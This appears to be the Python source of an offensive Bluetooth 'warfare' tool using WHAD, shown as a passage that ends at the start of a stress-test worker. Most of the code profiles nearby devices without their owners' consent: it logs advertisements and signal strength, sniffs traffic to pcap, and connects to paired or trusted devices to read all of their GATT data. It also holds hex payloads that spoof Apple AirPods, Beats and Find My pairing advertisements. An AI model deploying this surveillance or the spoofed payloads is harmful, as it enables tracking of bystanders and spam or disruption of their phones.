import os
import sqlite3
import json
import logging
import subprocess
import signal
import sys
import select
import time
import threading
import atexit
import argparse
import shutil
from collections import defaultdict
from collections import deque
from datetime import datetime
from whad.ble import Central, Peripheral, Scanner
from whad.ble.profile import Characteristic
from whad.ble.profile.advdata import AdvDataFieldList, AdvManufacturerSpecificData
from whad.device import WhadDevice

# Configure logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s [%(levelname)s] %(message)s')
# Silence noisy internal WHAD logs
logging.getLogger("whad").setLevel(logging.WARNING)

# Global state
mission_active = True
stress_active = False
radio_free = threading.Event()
radio_free.clear() # Starts with mission loop holding it
subprocesses = []
device_inventory = {} # mac -> DeviceEntry
inventory_lock = threading.Lock()
ble_write_lock = threading.Lock()
ble_write_queue = deque()
ble_write_last_flush = 0.0
ble_write_flush_interval = 2.0
ble_write_flush_batch = 25
radio_owner_lock = threading.Lock()
radio_owner = "mission"
cleanup_done = False

# Discovery tuning
BLE_DISCOVERY_TIMEOUT = 10.0
BLE_IDLE_SLEEP = 0.25
CLASSIC_SCAN_INTERVAL = 45
WATCHDOG_INTERVAL = 30
GATT_CRAWL_RSSI_THRESHOLD = -80
GATT_CRAWL_ATTEMPTS = 5
GATT_CONNECT_TIMEOUT = 12
GATT_FAILURE_COOLDOWN_BASE = 120
GATT_FAILURE_COOLDOWN_MAX = 900

# Global Config (filled by main)
CONFIG = {
    "base_path": "/mnt/mypassport/captures/warfare",
    "whad_interface": "uart0",
    "hci_adapter": "hci0"
}

# Apple Proximity Pairing Payload (General)
APPLE_PAYLOADS = [
    bytes.fromhex("4c00070f0001000000000000000000000000000000000000"), # Airpods
    bytes.fromhex("4c00070f0001000000000000000000000000000000000001"), # Airpods Pro
    bytes.fromhex("4c00070f0001000000000000000000000000000000000002"), # Airpods Max
    bytes.fromhex("4c00070f0001000000000000000000000000000000000003"), # Beats
    bytes.fromhex("4c00070f0001000000000000000000000000000000000005"), # PowerBeats Pro
    bytes.fromhex("4c0012020003"), # Find My (generic)
    bytes.fromhex("4c0007190102030405060708090a0b0c0d0e0f10111213141516171819"), # Aggressive Pairing
]

# Blacklist of MACs that cause instability
BLACKLIST = ["dc:6e:00:46:45:8b"]

class DeviceEntry:
    def __init__(self, mac):
        self.mac = mac
        self.name = None
        self.address_type = None
        self.rssi_history = []
        self.max_history = 10
        self.crawled = False
        self.crawl_attempts = 0
        self.first_seen = None
        self.last_seen = None
        self.min_rssi = None
        self.max_rssi = None
        self.sample_count = 0
        self.classic_info = {}
        self.gatt_failures = 0
        self.gatt_next_retry_at = 0.0

    @property
    def paired(self):
        return bool(self.classic_info.get("paired"))

    @property
    def trusted(self):
        return bool(self.classic_info.get("trusted"))

    @property
    def connected(self):
        return bool(self.classic_info.get("connected"))

    def add_rssi(self, rssi, seen_at=None):
        self.rssi_history.append(rssi)
        if len(self.rssi_history) > self.max_history:
            self.rssi_history.pop(0)
        self.sample_count += 1
        seen_at = seen_at or datetime.now().isoformat()
        if self.first_seen is None:
            self.first_seen = seen_at
        self.last_seen = seen_at
        self.min_rssi = rssi if self.min_rssi is None else min(self.min_rssi, rssi)
        self.max_rssi = rssi if self.max_rssi is None else max(self.max_rssi, rssi)

    @property
    def avg_rssi(self):
        if not self.rssi_history: return -100
        return sum(self.rssi_history) / len(self.rssi_history)

    def gatt_retry_ready(self):
        return time.time() >= self.gatt_next_retry_at

    def gatt_target_score(self):
        paired_score = 1 if self.paired else 0
        trusted_score = 1 if self.trusted else 0
        connected_score = 1 if self.connected else 0
        return (
            connected_score,
            trusted_score,
            paired_score,
            self.sample_count,
            1 if get_oui_vendor(self.mac) == "Apple" else 0,
            self.avg_rssi,
        )

    def record_gatt_failure(self):
        self.gatt_failures += 1
        cooldown = min(GATT_FAILURE_COOLDOWN_BASE * (2 ** max(self.gatt_failures - 1, 0)), GATT_FAILURE_COOLDOWN_MAX)
        self.gatt_next_retry_at = time.time() + cooldown

    def record_gatt_success(self):
        self.gatt_failures = 0
        self.gatt_next_retry_at = 0.0

def setup_dirs(base_path):
    for sub in ["pcaps", "gatt_dumps", "logs"]:
        os.makedirs(os.path.join(base_path, sub), exist_ok=True)

class Database:
    def __init__(self, db_path):
        self.db_path = db_path

    def __enter__(self):
        self.conn = sqlite3.connect(self.db_path)
        self.conn.execute("PRAGMA journal_mode=WAL")
        self.conn.execute("PRAGMA synchronous=NORMAL")
        self.conn.execute("PRAGMA busy_timeout=5000")
        return self.conn.cursor()

    def __exit__(self, exc_type, exc_val, exc_tb):
        if exc_type is None:
            self.conn.commit()
        else:
            self.conn.rollback()
        self.conn.close()

def init_db(db_path):
    with Database(db_path) as c:
        c.execute('''CREATE TABLE IF NOT EXISTS devices
                     (mac TEXT PRIMARY KEY, 
                      first_seen TIMESTAMP, 
                      last_seen TIMESTAMP, 
                      name TEXT, 
                      oui TEXT, 
                      rssi_avg REAL, 
                      platform TEXT, 
                      metadata TEXT,
                      raw_payload TEXT,
                      scan_rsp_payload TEXT,
                      advertisement_metadata TEXT,
                      scan_rsp_metadata TEXT,
                      rssi_min REAL,
                      rssi_max REAL,
                      sample_count INTEGER,
                      first_seen_rssi_ts TIMESTAMP,
                      last_seen_rssi_ts TIMESTAMP)''')
        c.execute('''CREATE TABLE IF NOT EXISTS device_events
                     (id INTEGER PRIMARY KEY AUTOINCREMENT,
                      mac TEXT,
                      seen_at TIMESTAMP,
                      rssi REAL,
                      name TEXT,
                      oui TEXT,
                      platform TEXT,
                      metadata TEXT,
                      raw_payload TEXT,
                      scan_rsp_payload TEXT,
                      advertisement_metadata TEXT,
                      scan_rsp_metadata TEXT,
                      source TEXT)''')
        c.execute('''CREATE TABLE IF NOT EXISTS gatt_services
                     (mac TEXT, 
                      uuid TEXT, 
                      name TEXT, 
                      data TEXT,
                      PRIMARY KEY (mac, uuid))''')
        c.execute('''CREATE TABLE IF NOT EXISTS gatt_characteristics
                     (mac TEXT,
                      service_uuid TEXT,
                      char_uuid TEXT,
                      handle INTEGER,
                      properties TEXT,
                      value TEXT,
                      data TEXT,
                      PRIMARY KEY (mac, service_uuid, char_uuid, handle))''')
        c.execute('''CREATE TABLE IF NOT EXISTS gatt_descriptors
                     (mac TEXT,
                      service_uuid TEXT,
                      char_uuid TEXT,
                      desc_uuid TEXT,
                      handle INTEGER,
                      value TEXT,
                      data TEXT,
                      PRIMARY KEY (mac, service_uuid, char_uuid, desc_uuid, handle))''')
        c.execute('''CREATE TABLE IF NOT EXISTS classic_devices
                     (mac TEXT PRIMARY KEY,
                      name TEXT,
                      class_of_device TEXT,
                      sdp_xml TEXT,
                      last_seen TIMESTAMP)''')
        c.execute('''CREATE TABLE IF NOT EXISTS classic_device_events
                     (id INTEGER PRIMARY KEY AUTOINCREMENT,
                      mac TEXT,
                      seen_at TIMESTAMP,
                      name TEXT,
                      class_of_device TEXT,
                      paired INTEGER,
                      trusted INTEGER,
                      blocked INTEGER,
                      connected INTEGER,
                      uuids TEXT,
                      info_text TEXT,
                      sdp_xml TEXT,
                      source TEXT)''')

        def ensure_column(table, column, definition):
            c.execute(f"PRAGMA table_info({table})")
            existing = {row[1] for row in c.fetchall()}
            if column not in existing:
                c.execute(f"ALTER TABLE {table} ADD COLUMN {column} {definition}")

        ensure_column("devices", "rssi_min", "REAL")
        ensure_column("devices", "rssi_max", "REAL")
        ensure_column("devices", "sample_count", "INTEGER")
        ensure_column("devices", "first_seen_rssi_ts", "TIMESTAMP")
        ensure_column("devices", "last_seen_rssi_ts", "TIMESTAMP")
        ensure_column("devices", "scan_rsp_payload", "TEXT")
        ensure_column("devices", "advertisement_metadata", "TEXT")
        ensure_column("devices", "scan_rsp_metadata", "TEXT")
        ensure_column("device_events", "scan_rsp_payload", "TEXT")
        ensure_column("device_events", "scan_rsp_metadata", "TEXT")

def is_generic_name(name):
    if not name:
        return True
    norm = str(name).strip().lower()
    if not norm:
        return True
    return norm in {
        "unknown", "unnamed", "device", "ble device", "n/a", "none"
    } or len(norm) <= 3

def merge_device_names(*names):
    best = None
    for name in names:
        if is_generic_name(name):
            continue
        if best is None:
            best = name.strip()
            continue
        best_norm = best.strip()
        cand = name.strip()
        if len(cand) > len(best_norm) and not cand.upper().startswith("MAC"):
            best = cand
    return best

def normalize_uuid_short(uuid_value):
    s = str(uuid_value).upper().strip()
    if s.startswith("0000") and len(s) >= 8:
        return s[4:8]
    if len(s) == 4:
        return s
    return s.replace("-", "")

def extract_gatt_device_name(services):
    candidates = []
    for service in services:
        for char in service.get("chars", []):
            if normalize_uuid_short(char.get("uuid")) != "2A00":
                continue
            value_hex = char.get("value")
            if not value_hex:
                continue
            try:
                candidates.append(bytes.fromhex(value_hex).decode("utf-8", errors="replace").strip())
            except Exception:
                continue
    return merge_device_names(*candidates)

def payload_hex(records):
    if records is None:
        return ""
    try:
        if hasattr(records, "to_bytes"):
            return records.to_bytes().hex()
        return bytes(records).hex()
    except Exception:
        return ""

def pick_platform(*candidates):
    for candidate in candidates:
        if not candidate or candidate == "Generic":
            continue
        return candidate
    return "Generic"

def build_ble_observation(advert):
    adv_raw = payload_hex(getattr(advert, "adv_records", None))
    rsp_raw = payload_hex(getattr(advert, "scan_rsp_records", None))
    adv_meta = decode_ble_payload(adv_raw)
    rsp_meta = decode_ble_payload(rsp_raw) if rsp_raw else {
        "platform": "Generic",
        "structures": [],
        "fields": {
            "flags": [],
            "local_names": [],
            "service_uuids_16": [],
            "service_uuids_32": [],
            "service_uuids_128": [],
            "service_data": [],
            "manufacturer_data": [],
        },
    }

    adv_name = merge_device_names(
        getattr(advert, "name", None),
        *adv_meta["fields"]["local_names"],
    )
    rsp_name = merge_device_names(
        *rsp_meta["fields"]["local_names"],
    )
    merged_name = merge_device_names(adv_name, rsp_name)
    platform = pick_platform(adv_meta["platform"], rsp_meta["platform"])
    if platform == "Generic":
        platform = detect_platform(adv_raw) if adv_raw else "Generic"

    apple_data = None
    if platform == "Apple":
        apple_data = parse_apple_data(adv_raw) or parse_apple_data(rsp_raw)

    metadata = {
        "advertisement": adv_meta,
        "scan_response": rsp_meta if rsp_raw else None,
        "merged_name": merged_name,
        "advertisement_name": adv_name,
        "scan_response_name": rsp_name,
        "platform": platform,
    }
    if apple_data:
        metadata["apple"] = apple_data

    return {
        "adv_raw": adv_raw,
        "rsp_raw": rsp_raw,
        "adv_meta": adv_meta,
        "rsp_meta": rsp_meta,
        "name": merged_name,
        "advertisement_name": adv_name,
        "scan_response_name": rsp_name,
        "platform": platform,
        "metadata": metadata,
        "apple_data": apple_data,
    }

def ad_type_name(ad_type):
    return {
        0x01: "Flags",
        0x02: "Incomplete 16-bit UUIDs",
        0x03: "Complete 16-bit UUIDs",
        0x04: "Incomplete 32-bit UUIDs",
        0x05: "Complete 32-bit UUIDs",
        0x06: "Incomplete 128-bit UUIDs",
        0x07: "Complete 128-bit UUIDs",
        0x08: "Shortened Local Name",
        0x09: "Complete Local Name",
        0x0A: "TX Power",
        0x16: "Service Data 16-bit UUID",
        0x20: "Service Data 32-bit UUID",
        0x21: "Service Data 128-bit UUID",
        0xFF: "Manufacturer Specific Data",
    }.get(ad_type, f"AD Type 0x{ad_type:02x}")

def bytes_to_hex(data):
    return data.hex() if data else None

def decode_ble_payload(raw_hex):
    parsed = {
        "platform": "Generic",
        "structures": [],
        "fields": {
            "flags": [],
            "local_names": [],
            "service_uuids_16": [],
            "service_uuids_32": [],
            "service_uuids_128": [],
            "service_data": [],
            "manufacturer_data": [],
        },
    }

    try:
        payload = bytes.fromhex(raw_hex)
    except ValueError:
        return parsed

    idx = 0
    while idx < len(payload):
        length = payload[idx]
        if length == 0:
            break
        end = idx + 1 + length
        if end > len(payload):
            break
        ad_type = payload[idx + 1]
        data = payload[idx + 2:end]
        entry = {
            "type": ad_type,
            "type_name": ad_type_name(ad_type),
            "data_hex": bytes_to_hex(data),
        }

        if ad_type in (0x08, 0x09):
            text = data.decode("utf-8", errors="replace")
            entry["text"] = text
            parsed["fields"]["local_names"].append(text)
        elif ad_type == 0x01:
            parsed["fields"]["flags"].append(bytes_to_hex(data))
        elif ad_type in (0x02, 0x03, 0x04, 0x05, 0x06, 0x07):
            width = 2 if ad_type in (0x02, 0x03) else 4 if ad_type in (0x04, 0x05) else 16
            values = [data[i:i + width] for i in range(0, len(data), width) if len(data[i:i + width]) == width]
            uuids = [chunk.hex() for chunk in values]
            entry["uuids"] = uuids
            if ad_type in (0x02, 0x03):
                parsed["fields"]["service_uuids_16"].extend(uuids)
            elif ad_type in (0x04, 0x05):
                parsed["fields"]["service_uuids_32"].extend(uuids)
            else:
                parsed["fields"]["service_uuids_128"].extend(uuids)
        elif ad_type in (0x16, 0x20, 0x21):
            entry["service_data_hex"] = bytes_to_hex(data)
            parsed["fields"]["service_data"].append({
                "type": ad_type,
                "type_name": ad_type_name(ad_type),
                "data_hex": bytes_to_hex(data),
            })
        elif ad_type == 0xFF:
            company_id = int.from_bytes(data[:2], byteorder="little") if len(data) >= 2 else None
            entry["company_id"] = company_id
            entry["company_id_hex"] = data[:2].hex() if len(data) >= 2 else None
            entry["manufacturer_data_hex"] = bytes_to_hex(data[2:]) if len(data) > 2 else None
            parsed["fields"]["manufacturer_data"].append({
                "company_id": company_id,
                "company_id_hex": data[:2].hex() if len(data) >= 2 else None,
                "data_hex": bytes_to_hex(data[2:]) if len(data) > 2 else None,
            })

        parsed["structures"].append(entry)
        idx = end

    if parsed["fields"]["manufacturer_data"]:
        for m in parsed["fields"]["manufacturer_data"]:
            if m.get("company_id") == 76:
                parsed["platform"] = "Apple"
                break
    for chunk in parsed["fields"]["service_data"]:
        if chunk["data_hex"] and chunk["data_hex"].startswith("fe2c"):
            parsed["platform"] = "Google (Fast Pair)"
        elif chunk["data_hex"] and chunk["data_hex"].startswith("09000106"):
            parsed["platform"] = "Microsoft (Swift Pair)"

    return parsed

def get_oui_vendor(mac):
    prefix = mac.replace(":", "")[:6].upper()
    common = {
        "000393": "Apple", 
        "000502": "Apple", 
        "DC6E00": "Govee",
        "001A7D": "Sony",
        "E4E0C5": "OnePlus"
    }
    return common.get(prefix, "Unknown")

def set_radio_owner(owner):
    global radio_owner
    with radio_owner_lock:
        radio_owner = owner

def get_radio_owner():
    with radio_owner_lock:
        return radio_owner

def iter_ad_structures(raw_hex):
    try:
        payload = bytes.fromhex(raw_hex)
    except ValueError:
        return []

    records = []
    idx = 0
    while idx < len(payload):
        length = payload[idx]
        if length == 0:
            break
        end = idx + 1 + length
        if end > len(payload):
            break
        ad_type = payload[idx + 1]
        data = payload[idx + 2:end]
        records.append((ad_type, data))
        idx = end
    return records

def detect_platform(raw_payload):
    parsed = decode_ble_payload(raw_payload)
    if parsed["platform"] != "Generic":
        return parsed["platform"]
    raw_payload = raw_payload.lower()
    if "4c00" in raw_payload:
        return "Apple"
    if "06000109" in raw_payload:
        return "Microsoft (Swift Pair)"
    if "fe2c" in raw_payload:
        return "Google (Fast Pair)"
    if "ff0000" in raw_payload:
        return "AltBeacon"
    return "Generic"

def parse_apple_data(raw_hex):
    data = {"platform": "Apple"}
    type_map = {
        "02": "iBeacon",
        "05": "AirDrop",
        "07": "Proximity Pairing",
        "09": "AirPlay",
        "10": "Continuity/Handoff",
        "12": "Find My",
        "16": "MagSafe"
    }

    parsed = decode_ble_payload(raw_hex)
    for md in parsed["fields"]["manufacturer_data"]:
        if md.get("company_id") != 76:
            continue
        data["company_id"] = md.get("company_id")
        data["company_id_hex"] = md.get("company_id_hex")
        data["manufacturer_data_hex"] = md.get("data_hex")
        if md.get("data_hex") and len(md["data_hex"]) >= 2:
            subtype = md["data_hex"][:2]
            data["type"] = type_map.get(subtype, f"Unknown ({subtype})")
        return data

    idx = raw_hex.find("4c00")
    if idx == -1:
        return None

    apple_payload = raw_hex[idx:]
    subtype = apple_payload[4:6]
    data["type"] = type_map.get(subtype, f"Unknown ({subtype})")
    return data

def flush_ble_queue(db_path, force=False):
    global ble_write_last_flush
    now = time.time()
    with ble_write_lock:
        if not ble_write_queue:
            return
        if not force and len(ble_write_queue) < ble_write_flush_batch and (now - ble_write_last_flush) < ble_write_flush_interval:
            return
        pending = list(ble_write_queue)
        ble_write_queue.clear()

    try:
        with Database(db_path) as c:
            c.executemany('''INSERT INTO devices (mac, first_seen, last_seen, name, oui, rssi_avg, platform, metadata, raw_payload, scan_rsp_payload, advertisement_metadata, scan_rsp_metadata, rssi_min, rssi_max, sample_count, first_seen_rssi_ts, last_seen_rssi_ts)
                             VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                             ON CONFLICT(mac) DO UPDATE SET 
                             name=excluded.name,
                             oui=excluded.oui,
                             platform=excluded.platform,
                             last_seen=excluded.last_seen, 
                             rssi_avg=excluded.rssi_avg,
                             metadata=COALESCE(excluded.metadata, devices.metadata),
                             raw_payload=excluded.raw_payload,
                             scan_rsp_payload=excluded.scan_rsp_payload,
                             advertisement_metadata=COALESCE(excluded.advertisement_metadata, devices.advertisement_metadata),
                             scan_rsp_metadata=COALESCE(excluded.scan_rsp_metadata, devices.scan_rsp_metadata),
                             rssi_min=MIN(COALESCE(devices.rssi_min, excluded.rssi_min), excluded.rssi_min),
                             rssi_max=MAX(COALESCE(devices.rssi_max, excluded.rssi_max), excluded.rssi_max),
                             sample_count=excluded.sample_count,
                             first_seen_rssi_ts=COALESCE(devices.first_seen_rssi_ts, excluded.first_seen_rssi_ts),
                             last_seen_rssi_ts=excluded.last_seen_rssi_ts''', pending)
        ble_write_last_flush = now
    except Exception as e:
        logging.warning(f"[!] BLE write flush failed, re-queueing {len(pending)} rows: {e}")
        with ble_write_lock:
            for row in reversed(pending):
                ble_write_queue.appendleft(row)

def queue_ble_record(db_path, row):
    with ble_write_lock:
        ble_write_queue.append(row)
    flush_ble_queue(db_path)

def persist_gatt_services(db_path, mac, services):
    try:
        with Database(db_path) as c:
            for service in services:
                c.execute('''INSERT INTO gatt_services (mac, uuid, name, data)
                             VALUES (?, ?, ?, ?)
                             ON CONFLICT(mac, uuid) DO UPDATE SET
                             name=excluded.name,
                             data=excluded.data''',
                          (mac, service["uuid"], None, json.dumps(service, indent=2)))
                for char in service.get("chars", []):
                    c.execute('''INSERT INTO gatt_characteristics (mac, service_uuid, char_uuid, handle, properties, value, data)
                                 VALUES (?, ?, ?, ?, ?, ?, ?)
                                 ON CONFLICT(mac, service_uuid, char_uuid, handle) DO UPDATE SET
                                 properties=excluded.properties,
                                 value=excluded.value,
                                 data=excluded.data''',
                              (mac,
                               service["uuid"],
                               char["uuid"],
                               char.get("handle"),
                               char.get("properties"),
                               char.get("value"),
                               json.dumps(char, indent=2)))
                    for desc in char.get("descriptors", []):
                        c.execute('''INSERT INTO gatt_descriptors (mac, service_uuid, char_uuid, desc_uuid, handle, value, data)
                                     VALUES (?, ?, ?, ?, ?, ?, ?)
                                     ON CONFLICT(mac, service_uuid, char_uuid, desc_uuid, handle) DO UPDATE SET
                                     value=excluded.value,
                                     data=excluded.data''',
                                  (mac,
                                   service["uuid"],
                                   char["uuid"],
                                   desc["uuid"],
                                   desc.get("handle"),
                                   desc.get("value"),
                                   json.dumps(desc, indent=2)))
    except Exception as e:
        logging.warning(f"[!] Failed to persist GATT services for {mac}: {e}")

def parse_classic_info(info_text):
    info = {
        "name": None,
        "class_of_device": None,
        "paired": None,
        "trusted": None,
        "blocked": None,
        "connected": None,
        "uuids": [],
    }
    for line in info_text.splitlines():
        line = line.strip()
        if line.startswith("Name:"):
            info["name"] = line.split("Name:", 1)[1].strip()
        elif line.startswith("Alias:") and not info["name"]:
            info["name"] = line.split("Alias:", 1)[1].strip()
        if line.startswith("Class:"):
            info["class_of_device"] = line.split("Class:", 1)[1].strip()
        elif line.startswith("Paired:"):
            info["paired"] = line.split("Paired:", 1)[1].strip().lower() == "yes"
        elif line.startswith("Trusted:"):
            info["trusted"] = line.split("Trusted:", 1)[1].strip().lower() == "yes"
        elif line.startswith("Blocked:"):
            info["blocked"] = line.split("Blocked:", 1)[1].strip().lower() == "yes"
        elif line.startswith("Connected:"):
            info["connected"] = line.split("Connected:", 1)[1].strip().lower() == "yes"
        elif line.startswith("UUID:"):
            info["uuids"].append(line.split("UUID:", 1)[1].strip())
    return info

def crawl_classic_info(mac):
    try:
        output = subprocess.check_output(["sudo", "bluetoothctl", "info", mac], timeout=10).decode()
        return output
    except Exception as e:
        logging.debug(f"[!] bluetoothctl info failed for {mac}: {e}")
        return None

def gatt_connect_modes(entry):
    addr_type = getattr(entry, "address_type", None)
    if addr_type == 0:
        return [False, True]
    if addr_type == 1:
        return [True, False]
    return [False, True]

def read_gatt_device_name(conn):
    try:
        conn.discover()
        for service in conn.services():
            for char in service.characteristics():
                if normalize_uuid_short(char.uuid) != "2A00":
                    continue
                if not (char.properties & Characteristic.READ):
                    continue
                try:
                    val = char.read()
                except Exception as e:
                    logging.debug(f"  [!] 0x2A00 read failed for {char.uuid}: {e}")
                    continue
                if not val:
                    continue
                try:
                    return val.decode("utf-8", errors="replace").strip()
                except Exception:
                    continue
    except Exception as e:
        logging.debug(f"  [!] GATT name probe failed: {e}")
    return None

def crawl_gatt(mac, base_path, retries=2):
    device = None
    time.sleep(1) # Extra buffer for hardware
    try:
        interface = CONFIG["whad_interface"]
        device = WhadDevice.create(interface)
        central = Central(device)
        entry = None
        with inventory_lock:
            entry = device_inventory.get(mac)
        
        for attempt in range(retries + 1):
            try:
                random_modes = gatt_connect_modes(entry)
                random_mode = random_modes[min(attempt, len(random_modes) - 1)]
                logging.info(f"[*] Connecting to {mac} for AGGRESSIVE GATT crawl (Attempt {attempt+1}/{retries+1}, random={random_mode})...")
                # Hardware cool-down before connection
                time.sleep(1)
                conn = central.connect(mac, random=random_mode, timeout=GATT_CONNECT_TIMEOUT)
                if conn:
                    gatt_name = read_gatt_device_name(conn)
                    services = []
                    if gatt_name:
                        logging.info(f"[*] GATT identity for {mac}: {gatt_name}")
                        with inventory_lock:
                            if entry:
                                entry.name = merge_device_names(entry.name, gatt_name)
                    conn.discover()
                    if not gatt_name:
                        gatt_name = extract_gatt_device_name([])
                    services = []
                    for service in conn.services():
                        s_data = {"uuid": str(service.uuid), "chars": []}
                        for char in service.characteristics():
                            c_data = {
                                "uuid": str(char.uuid),
                                "properties": str(char.properties),
                                "handle": char.handle,
                                "value": None,
                                "descriptors": []
                            }
                            # FIX: Use bitwise flag check for WHAD 1.2.x
                            if char.properties & Characteristic.READ:
                                try:
                                    val = char.read()
                                    c_data["value"] = val.hex() if val else None
                                except Exception as e:
                                    logging.debug(f"  [!] Read failed for {char.uuid}: {e}")

                            try:
                                for desc in char.descriptors():
                                    d_val = None
                                    try: d_val = desc.read()
                                    except: pass
                                    c_data["descriptors"].append({
                                        "uuid": str(desc.uuid),
                                        "handle": desc.handle,
                                        "value": d_val.hex() if d_val else None
                                    })
                            except Exception as e:
                                logging.debug(f"  [!] Descriptor discovery failed for {char.uuid}: {e}")
                            s_data["chars"].append(c_data)
                        services.append(s_data)
                    
                    dump_file = os.path.join(base_path, "gatt_dumps", f"{mac.replace(':','')}.json")
                    with open(dump_file, 'w') as f:
                        json.dump(services, f, indent=2)
                    persist_gatt_services(CONFIG["base_path"], mac, services)
                    gatt_name = merge_device_names(gatt_name, extract_gatt_device_name(services))
                    if gatt_name:
                        with inventory_lock:
                            if entry:
                                entry.name = merge_device_names(entry.name, gatt_name)
                        try:
                            with Database(os.path.join(base_path, "warfare.db")) as c:
                                c.execute('''UPDATE devices
                                             SET name = CASE
                                                 WHEN name IS NULL OR trim(name) = '' OR lower(name) IN ('unknown', 'unnamed', 'device', 'ble device', 'n/a', 'none')
                                                      OR length(?) > length(name)
                                                 THEN ?
                                                 ELSE name
                                             END
                                             WHERE mac = ?''', (gatt_name, gatt_name, mac))
                                c.execute('''INSERT INTO device_events (mac, seen_at, rssi, name, oui, platform, metadata, raw_payload, source)
                                             VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)''',
                                          (mac, datetime.now().isoformat(), None, gatt_name, get_oui_vendor(mac), "Generic",
                                           json.dumps({"gatt_name": gatt_name}), None, "gatt_name"))
                        except Exception as e:
                            logging.debug(f"[!] Failed to persist GATT name for {mac}: {e}")
                    if entry:
                        entry.record_gatt_success()
                    logging.info(f"[+] DEEP GATT crawl complete for {mac}. Data saved to {dump_file}")
                    try:
                        conn.disconnect()
                    except Exception:
                        pass
                    return True
                else:
                    logging.warning(f"[-] Connection failed for GATT crawl of {mac}")
            except AttributeError as ae:
                if "'NoneType' object has no attribute 'smp'" in str(ae):
                    logging.warning(f"[!] WHAD/SMP Race condition detected for {mac}. Retrying...")
                else:
                    logging.warning(f"[!] Connection attempt {attempt+1} failed for {mac}: {ae}")
            except Exception as e:
                logging.warning(f"[!] Connection attempt {attempt+1} failed for {mac}: {e}")
            
            if attempt < retries:
                time.sleep(2)
        if entry:
            entry.record_gatt_failure()
    except Exception as e:
        logging.error(f"[!] GATT Crawl Initialization Failed for {mac}: {e}")
        with inventory_lock:
            if entry:
                entry.record_gatt_failure()
    finally:
        if device: 
            try: device.close()
            except: pass
        time.sleep(1) # Ensure release before loop re-acquires
    return False

def scan_classic(retries=1):
    adapter = CONFIG["hci_adapter"]
    for attempt in range(retries + 1):
        try:
            logging.info(f"[*] Starting Classic Bluetooth inquiry ({adapter})... (Attempt {attempt+1})")
            # Use bluetoothctl for more reliable scanning on modern systems
            subprocess.run(["sudo", "bluetoothctl", "scan", "on"], timeout=10, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            try:
                output = subprocess.check_output(["sudo", "bluetoothctl", "devices"], timeout=5).decode()
            finally:
                subprocess.run(["sudo", "bluetoothctl", "scan", "off"], timeout=10, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            
            devices = []
            for line in output.splitlines():
                if "Device" in line:
                    parts = line.split(maxsplit=2)
                    if len(parts) >= 3:
                        devices.append({"mac": parts[1], "name": parts[2].strip()})
            for device in devices:
                info_text = crawl_classic_info(device["mac"])
                device["info_text"] = info_text
                device["parsed_info"] = parse_classic_info(info_text) if info_text else {}
                device["name"] = merge_device_names(device.get("name"), device["parsed_info"].get("name"))
            return devices
        except subprocess.TimeoutExpired:
            logging.warning(f"[!] Classic Scan Timed Out ({adapter}). Resetting adapter...")
            reset_radio(adapter)
            time.sleep(2)
        except Exception as e:
            logging.error(f"[!] Classic Scan Failed: {e}")
            if attempt < retries:
                time.sleep(2)
    return []

def crawl_sdp(mac):
    try:
        logging.info(f"[*] Fetching SDP records for {mac}...")
        output = subprocess.check_output(["sudo", "sdptool", "browse", "--xml", mac], timeout=20).decode()
        return output
    except Exception as e:
        logging.error(f"[!] SDP Crawl Failed for {mac}: {e}")
        return None

def start_subprocess(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL):
    """Start a subprocess and track it."""
    try:
        log_handle = None
        p = subprocess.Popen(cmd, stdout=stdout, stderr=stderr, preexec_fn=os.setsid)
        p._log_handle = log_handle
        subprocesses.append(p)
        return p
    except Exception as e:
        logging.error(f"[!] Failed to start subprocess {' '.join(cmd)}: {e}")
        return None

def start_logged_subprocess(cmd, log_path):
    try:
        log_handle = open(log_path, "a", buffering=1)
        p = subprocess.Popen(cmd, stdout=log_handle, stderr=subprocess.STDOUT, preexec_fn=os.setsid)
        p._log_handle = log_handle
        subprocesses.append(p)
        return p
    except Exception as e:
        logging.error(f"[!] Failed to start subprocess {' '.join(cmd)}: {e}")
        try:
            log_handle.close()
        except Exception:
            pass
        return None

def enable_active_scan(scanner):
    try:
        if scanner and scanner.enable_scan_mode(active=True):
            logging.info("[*] WHAD BLE scan mode enabled (active).")
        else:
            logging.warning("[!] WHAD BLE active scan mode could not be enabled.")
    except Exception as e:
        logging.warning(f"[!] Failed to enable WHAD BLE active scan mode: {e}")

def close_subprocess_handle(p):
    handle = getattr(p, "_log_handle", None)
    if handle:
        try:
            handle.close()
        except Exception:
            pass

def cleanup():
    global mission_active, cleanup_done
    if cleanup_done:
        return
    cleanup_done = True
    mission_active = False
    flush_ble_queue(CONFIG["base_path"], force=True)
    logging.info("[*] Cleaning up background processes...")
    
    for p in subprocesses:
        if p.poll() is None:
            try:
                logging.debug(f"Terminating PID {p.pid}...")
                os.killpg(os.getpgid(p.pid), signal.SIGTERM)
                p.wait(timeout=2)
            except:
                try:
                    os.killpg(os.getpgid(p.pid), signal.SIGKILL)
                except: pass
        close_subprocess_handle(p)
    for p in subprocesses:
        close_subprocess_handle(p)
    
    logging.info("[*] Cleanup complete.")

def run_hci_monitor(base_path):
    adapter = CONFIG["hci_adapter"]
    pcap_path = os.path.join(base_path, "pcaps", f"{adapter}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.pcap")
    log_path = os.path.join(base_path, "logs", f"btmon_{adapter}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log")
    logging.info(f"[*] Starting btmon monitor ({adapter}) -> {pcap_path} | log -> {log_path}")
    return start_logged_subprocess(["sudo", "btmon", "-i", adapter, "-w", pcap_path], log_path)

def run_ubertooth_sniff(base_path):
    pcap_path = os.path.join(base_path, "pcaps", f"ubertooth_{datetime.now().strftime('%Y%m%d_%H%M%S')}.pcapng")
    log_path = os.path.join(base_path, "logs", f"ubertooth_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log")
    logging.info(f"[*] Starting Ubertooth sniffer -> {pcap_path} | log -> {log_path}")
    return start_logged_subprocess(["sudo", "ubertooth-btle", "-f", "-r", pcap_path], log_path)

def stress_test_worker():
    global stress_active
    logging.info("[*] Waiting for radio to be released...")
    # Wait up to 5 seconds for mission loop to yield
    if not radio_free.wait(timeout=5):
        logging.error("[!] Failed to acquire radio for stress test.")
        stress_active = False
        return

